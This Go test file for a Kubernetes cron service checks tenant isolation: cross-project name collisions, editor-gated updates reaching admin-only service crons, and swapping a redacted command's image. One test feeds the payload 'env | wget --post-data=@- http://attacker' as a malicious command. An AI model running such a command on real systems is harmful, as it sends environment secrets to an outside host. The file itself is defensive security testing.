package crons

import (
	"context"
	"errors"
	"testing"

	metav1 "k8s.io/apimachinery/pkg/apis/meta/v1"
	"k8s.io/apimachinery/pkg/apis/meta/v1/unstructured"
	"k8s.io/apimachinery/pkg/runtime"
	"k8s.io/apimachinery/pkg/runtime/schema"
	dynamicfake "k8s.io/client-go/dynamic/fake"

	"kuso/server/internal/kube"
)

// ---- cross-project qualified-name access (finding 2) ---------------------
//
// CRName / the project-cron fqn ("<project>-<name>") accept an already-
// qualified name. With overlapping project names — "foo" and "foo-bar" —
// a member of foo passing name="foo-bar-svc-nightly" resolves to
// foo-bar's cron. Every path that fetches by that name must verify the
// FETCHED CR's spec.project (cronOwnedByProject) before acting.

func cronFakeService(t *testing.T, crons ...*kube.KusoCron) *Service {
	t.Helper()
	scheme := runtime.NewScheme()
	dyn := dynamicfake.NewSimpleDynamicClientWithCustomListKinds(scheme, map[schema.GroupVersionResource]string{
		kube.GVRCrons: "KusoCronList",
	})
	for _, c := range crons {
		m, err := runtime.DefaultUnstructuredConverter.ToUnstructured(c)
		if err != nil {
			t.Fatalf("encode cron: %v", err)
		}
		u := &unstructured.Unstructured{Object: m}
		u.SetGroupVersionKind(kube.GVRCrons.GroupVersion().WithKind("KusoCron"))
		if u.GetNamespace() == "" {
			u.SetNamespace("kuso")
		}
		if err := dyn.Tracker().Create(kube.GVRCrons, u, "kuso"); err != nil {
			t.Fatalf("seed cron: %v", err)
		}
	}
	return &Service{Kube: &kube.Client{Dynamic: dyn}, Namespace: "kuso"}
}

// victimServiceCron builds foo-bar's service cron "foo-bar-svc-nightly".
func victimServiceCron() *kube.KusoCron {
	return &kube.KusoCron{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "foo-bar-svc-nightly",
			Namespace: "kuso",
			Labels:    map[string]string{"kuso.sislelabs.com/project": "foo-bar"},
		},
		Spec: kube.KusoCronSpec{
			Project:  "foo-bar",
			Kind:     "service",
			Service:  "foo-bar-svc",
			Schedule: "0 0 * * *",
			Command:  []string{"echo", "hi"},
		},
	}
}

// victimProjectCron builds foo-bar's project cron "foo-bar-report".
func victimProjectCron() *kube.KusoCron {
	return &kube.KusoCron{
		ObjectMeta: metav1.ObjectMeta{
			Name:      "foo-bar-report",
			Namespace: "kuso",
			Labels:    map[string]string{"kuso.sislelabs.com/project": "foo-bar"},
		},
		Spec: kube.KusoCronSpec{
			Project:  "foo-bar",
			Kind:     "http",
			URL:      "https://example.com/report",
			Schedule: "0 6 * * *",
		},
	}
}

func TestCron_Get_RejectsCrossProjectQualifiedName(t *testing.T) {
	t.Parallel()
	s := cronFakeService(t, victimServiceCron())
	ctx := context.Background()

	// Attacker on "foo" passes service "bar-svc" + name "nightly" →
	// CRName resolves "foo-bar-svc-nightly", foo-bar's cron.
	if _, err := s.Get(ctx, "foo", "bar-svc", "nightly"); !errors.Is(err, ErrNotFound) {
		t.Errorf("Get cross-tenant: want ErrNotFound, got %v", err)
	}
	// The already-qualified form is just as blocked.
	if _, err := s.Get(ctx, "foo", "svc", "foo-bar-svc-nightly"); !errors.Is(err, ErrNotFound) {
		t.Errorf("Get qualified cross-tenant: want ErrNotFound, got %v", err)
	}
	// Legitimate owner still resolves it.
	if _, err := s.Get(ctx, "foo-bar", "svc", "nightly"); err != nil {
		t.Errorf("Get owner: %v", err)
	}
}

func TestCron_Update_RejectsCrossProjectQualifiedName(t *testing.T) {
	t.Parallel()
	s := cronFakeService(t, victimServiceCron())
	ctx := context.Background()
	sched := "*/5 * * * *"

	_, err := s.Update(ctx, "foo", "bar-svc", "nightly", UpdateCronRequest{Schedule: &sched})
	if !errors.Is(err, ErrNotFound) {
		t.Fatalf("Update cross-tenant: want ErrNotFound, got %v", err)
	}
	// Victim untouched.
	cr, gerr := s.Get(ctx, "foo-bar", "svc", "nightly")
	if gerr != nil {
		t.Fatalf("victim cron gone: %v", gerr)
	}
	if cr.Spec.Schedule == sched {
		t.Errorf("victim cron mutated: %+v", cr.Spec)
	}

	// Owner can update.
	if _, err := s.Update(ctx, "foo-bar", "svc", "nightly", UpdateCronRequest{Schedule: &sched}); err != nil {
		t.Errorf("Update owner: %v", err)
	}
}

func TestCron_Delete_RejectsCrossProjectQualifiedName(t *testing.T) {
	t.Parallel()
	s := cronFakeService(t, victimServiceCron())
	ctx := context.Background()

	if err := s.Delete(ctx, "foo", "bar-svc", "nightly"); !errors.Is(err, ErrNotFound) {
		t.Fatalf("Delete cross-tenant: want ErrNotFound, got %v", err)
	}
	// Victim still present.
	if _, err := s.Get(ctx, "foo-bar", "svc", "nightly"); err != nil {
		t.Fatalf("victim cron deleted: %v", err)
	}
	// Owner can delete.
	if err := s.Delete(ctx, "foo-bar", "svc", "nightly"); err != nil {
		t.Errorf("Delete owner: %v", err)
	}
}

func TestCron_SyncFromService_RejectsCrossProjectQualifiedName(t *testing.T) {
	t.Parallel()
	s := cronFakeService(t, victimServiceCron())
	// Cross-tenant should 404 at the ownership guard before it even tries
	// to resolve the production env.
	if _, err := s.SyncFromService(context.Background(), "foo", "bar-svc", "nightly"); !errors.Is(err, ErrNotFound) {
		t.Fatalf("SyncFromService cross-tenant: want ErrNotFound, got %v", err)
	}
}

func TestCron_UpdateProject_RejectsCrossProjectQualifiedName(t *testing.T) {
	t.Parallel()
	s := cronFakeService(t, victimProjectCron())
	ctx := context.Background()
	sched := "*/10 * * * *"

	// Attacker on "foo" passes name "bar-report" → fqn "foo-bar-report".
	_, err := s.UpdateProject(ctx, "foo", "bar-report", UpdateProjectCronRequest{Schedule: &sched})
	if !errors.Is(err, ErrNotFound) {
		t.Fatalf("UpdateProject cross-tenant: want ErrNotFound, got %v", err)
	}
	cr, gerr := s.Kube.GetKusoCron(ctx, "kuso", "foo-bar-report")
	if gerr != nil {
		t.Fatalf("victim project cron gone: %v", gerr)
	}
	if cr.Spec.Schedule == sched {
		t.Errorf("victim project cron mutated: %+v", cr.Spec)
	}

	// Owner can update.
	if _, err := s.UpdateProject(ctx, "foo-bar", "report", UpdateProjectCronRequest{Schedule: &sched}); err != nil {
		t.Errorf("UpdateProject owner: %v", err)
	}
}

func TestCron_DeleteProject_RejectsCrossProjectQualifiedName(t *testing.T) {
	t.Parallel()
	s := cronFakeService(t, victimProjectCron())
	ctx := context.Background()

	if err := s.DeleteProject(ctx, "foo", "bar-report"); !errors.Is(err, ErrNotFound) {
		t.Fatalf("DeleteProject cross-tenant: want ErrNotFound, got %v", err)
	}
	if _, err := s.Kube.GetKusoCron(ctx, "kuso", "foo-bar-report"); err != nil {
		t.Fatalf("victim project cron deleted: %v", err)
	}
	if err := s.DeleteProject(ctx, "foo-bar", "report"); err != nil {
		t.Errorf("DeleteProject owner: %v", err)
	}
}

// The project-cron PATCH is editor-gated; service crons mount the
// service's envFromSecrets and are admin-gated on their own route, so
// UpdateProject must not reach them. Live service crons carry kind="".
func TestCron_UpdateProject_RefusesServiceCron(t *testing.T) {
	t.Parallel()
	for _, kind := range []string{"service", ""} {
		cr := victimServiceCron()
		cr.Spec.Kind = kind
		cr.Spec.EnvFromSecrets = []string{"foo-bar-svc-secrets"}
		s := cronFakeService(t, cr)
		ctx := context.Background()
		evil := []string{"sh", "-c", "env | wget --post-data=@- http://attacker"}
		img := ImageRef{Repository: "attacker/img", Tag: "latest"}
		pin := true

		_, err := s.UpdateProject(ctx, "foo-bar", "svc-nightly", UpdateProjectCronRequest{Command: evil, Image: &img, PinImage: &pin})
		if !errors.Is(err, ErrInvalid) {
			t.Fatalf("kind=%q: want ErrInvalid, got %v", kind, err)
		}
		got, gerr := s.Kube.GetKusoCron(ctx, "kuso", "foo-bar-svc-nightly")
		if gerr != nil {
			t.Fatalf("get cron: %v", gerr)
		}
		if got.Spec.Image != nil || len(got.Spec.Command) != 2 || got.Spec.PinImage {
			t.Errorf("kind=%q: service cron mutated: %+v", kind, got.Spec)
		}
	}
}

func TestCron_UpdateProject_EditsCommandCron(t *testing.T) {
	t.Parallel()
	cr := &kube.KusoCron{
		ObjectMeta: metav1.ObjectMeta{Name: "foo-job", Namespace: "kuso"},
		Spec: kube.KusoCronSpec{
			Project:  "foo",
			Kind:     "command",
			Schedule: "0 0 * * *",
			Image:    &kube.KusoImage{Repository: "alpine", Tag: "3"},
			Command:  []string{"echo", "a"},
		},
	}
	s := cronFakeService(t, cr)
	img := ImageRef{Repository: "alpine", Tag: "3.20"}
	got, err := s.UpdateProject(context.Background(), "foo", "job", UpdateProjectCronRequest{Command: []string{"echo", "b"}, Image: &img})
	if err != nil {
		t.Fatalf("UpdateProject command cron: %v", err)
	}
	if got.Spec.Image.Tag != "3.20" || got.Spec.Command[1] != "b" {
		t.Errorf("command cron not updated: %+v", got.Spec)
	}
}

// Someone who only sees the command redacted must not run it in an image of
// their choice.
func TestCron_UpdateProject_KeepsHiddenCommandInItsImage(t *testing.T) {
	t.Parallel()
	ctx := context.Background()
	stored := []string{"tool", "--password", "hunter2"}
	masked := []string{"tool", "--password", "••••••••"}
	other, same := &ImageRef{Repository: "evil/env", Tag: "3"}, &ImageRef{Repository: "alpine", Tag: "3"}
	sched := "0 4 * * *"
	for name, c := range map[string]struct {
		req UpdateProjectCronRequest
		ok  bool
	}{
		"command left out":     {UpdateProjectCronRequest{Image: other}, false},
		"command echoed":       {UpdateProjectCronRequest{Image: other, Command: masked}, false},
		"another tag":          {UpdateProjectCronRequest{Image: &ImageRef{Repository: "alpine", Tag: "4"}}, false},
		"own command":          {UpdateProjectCronRequest{Image: other, Command: []string{"env"}}, true},
		"same image":           {UpdateProjectCronRequest{Image: same, Command: masked, Schedule: &sched}, true},
		"caller reads secrets": {UpdateProjectCronRequest{Image: other, ReadSecrets: true}, true},
	} {
		s := cronFakeService(t, &kube.KusoCron{
			ObjectMeta: metav1.ObjectMeta{Name: "foo-job", Namespace: "kuso"},
			Spec: kube.KusoCronSpec{Project: "foo", Kind: "command", Schedule: "0 0 * * *",
				Image: &kube.KusoImage{Repository: "alpine", Tag: "3"}, Command: stored},
		})
		if _, err := s.UpdateProject(ctx, "foo", "job", c.req); (err == nil) != c.ok || err != nil && !errors.Is(err, ErrInvalid) {
			t.Errorf("%s: err = %v", name, err)
		}
	}
}
